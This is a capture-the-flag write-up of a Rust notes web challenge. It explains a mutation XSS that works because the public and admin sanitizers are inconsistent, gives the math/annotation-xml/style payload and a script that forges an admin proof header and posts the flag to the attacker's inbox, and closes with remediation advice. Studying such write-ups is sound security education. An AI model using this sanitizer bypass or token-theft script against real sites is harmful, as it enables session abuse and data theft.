# amoniak

| Field | Details |
| :--- | :--- |
| **Event** | TECHFEST 2026 (Qualification) |
| **Category** | Web Exploitation |
| **Vulnerability** | Mutation XSS, Sanitizer Inconsistency, CSP Nonce Bypass |
| **Tools** | Browser DevTools, Burp Suite, SHA-256 JS (geraintluff) |

## Overview
A Rust notes application has an admin bot holding the flag behind an admin-only endpoint. The public and admin sanitizers allow different tag sets, and the admin re-renders raw HTML from `note.source` rather than the public sanitizer output. This inconsistency enables a **mutation XSS** using `math`, `annotation-xml`, and `style`, which is used to read the review token and CSP nonce, compute `x-review-proof`, and steal the flag.

## Reconnaissance & Analysis
A URL and a source ZIP are provided:

![amoniak web page](./assets/01.png)

The source code shows an admin bot. The flag endpoint is only reachable by an admin holding a session:

![Admin bot in source code](./assets/02.png)

In `main.js`, the admin has a `secret` used as the session. Classic XSS via `document.cookie` is impossible because the cookie is `HttpOnly`.

In `markdown.rs`, the render path sets `unsafe` to `true`, so input is rendered as HTML and then passed to the sanitizer:

![markdown.rs: unsafe render](./assets/03.png)

`sanitize.rs` holds the allowed tag list:

![Sanitizer tag list](./assets/04.png)

Tags are split into *document tags* and *rich preview tags*. Preview adds tags such as `math`, `annotation-xml`, and `style`:

![Rich preview tags](./assets/05.png)

There are 2 sanitize modes, public and review. The extra tags are only granted to the review mode:

![Two sanitize modes](./assets/06.png)

In `notes.rs`, a public user's note goes through the public preview sanitizer, so disallowed tags are stripped:

![notes.rs: public sanitizer](./assets/07.png)

![notes.rs: code excerpt](./assets/08.png)

But `admin.rs` differs: the admin does not render the public sanitizer output. It re-reads `note.source` and runs the admin sanitizer. So `math`, `annotation-xml`, `style` are stripped for the user but pass for the admin:

![admin.rs: re-render](./assets/09.png)

How the admin fetches the flag: the endpoint needs an `x-review-proof` header, produced by `review_proof` as `sha256(review-token + ":" + csp-nonce)`. A hint notes the admin runs over internal HTTP, so `crypto.subtle` is unavailable and SHA-256 must be computed in pure JS:

![sha256 and nonce hint](./assets/10.png)

Token and nonce come from the admin meta tags:

```javascript
document.querySelector('meta[name=review-token]').content
document.querySelector('meta[name=csp-nonce]').content
```

## Vulnerability Root Cause

1. **Inconsistent sanitizers across contexts**: public and admin tag allowlists differ, so HTML that is "safe" on one side is dangerous on the other.
2. **Re-parse from raw source**: the admin uses `note.source` instead of the public sanitized output, opening a DOM mutation path.
3. **Mutation XSS (mXSS)**: during sanitization the `<style>` content is treated as text; after the sanitizer removes the `encoding="text/html"` attribute on `annotation-xml` and the HTML is re-parsed, tags inside `style` become live elements.
4. **CSP nonce readable from the DOM**: the nonce sits in a meta tag and is part of the proof, letting XSS forge the authentication header.

## Exploitation

The payload structure:

```html
<math>
    <annotation-xml encoding="text/html">
        <style>
            <img src=x onerror="">
        </style>
    </annotation-xml>
</math>
```

Why `<img>` survives: at sanitize time the `style` content is still text. The `encoding="text/html"` attribute influences how the `style` content is processed, and since `encoding` is not allowed, the sanitizer removes it. The HTML is then re-parsed and the tag inside `style` becomes active. That change is the *mutation*.

Inside `onerror`, the payload reads admin token and nonce, computes the proof with pure-JS SHA-256, and calls the flag endpoint:

```javascript
var token = document.querySelector('meta[name=review-token]').content;
var nonce = document.querySelector('meta[name=csp-nonce]').content;
var proof = sha256(token + ':' + nonce);
fetch('/api/admin/flag', {
  headers: { 'x-review-proof': proof }
})
.then(res =>
  res.text().then(txt =>
    fetch('/u/budi/inbox', {
      method: 'POST',
      body: new URLSearchParams({
        body: 'STATUS ' + res.status + ' ' + txt
      })
    })
  )
);
```

The pure JS SHA-256 implementation comes from https://geraintluff.github.io/sha256/. The working payload was the one-liner version:

![One-line payload](./assets/11.png)

The payload is saved as a note and reported to the admin. After a short wait, check your own inbox (`budi`) for the flag endpoint response:

![Inbox with the flag](./assets/12.png)

AI session history: https://chat.deepseek.com/share/msj8u76aog6y4mu5kq

## Remediation

- **One sanitizer, one policy**: use the same sanitizer configuration for every role, or better, re-sanitize at render time with the strictest policy.
- **Do not re-parse from raw source**: render from sanitized output, never from the original `note.source`.
- **Nonces must not be readable by scripts**: do not expose sensitive values in the DOM; use a `Content-Security-Policy` header with `strict-dynamic` and a nonce that cannot be abused as proof material.
- **Authentication proofs must depend on a server secret**: avoid deriving proofs from values visible on the admin page (token + nonce), since XSS can compute them itself.

## Flag

```text
TECHFEST2026{mutationggekseses}
```
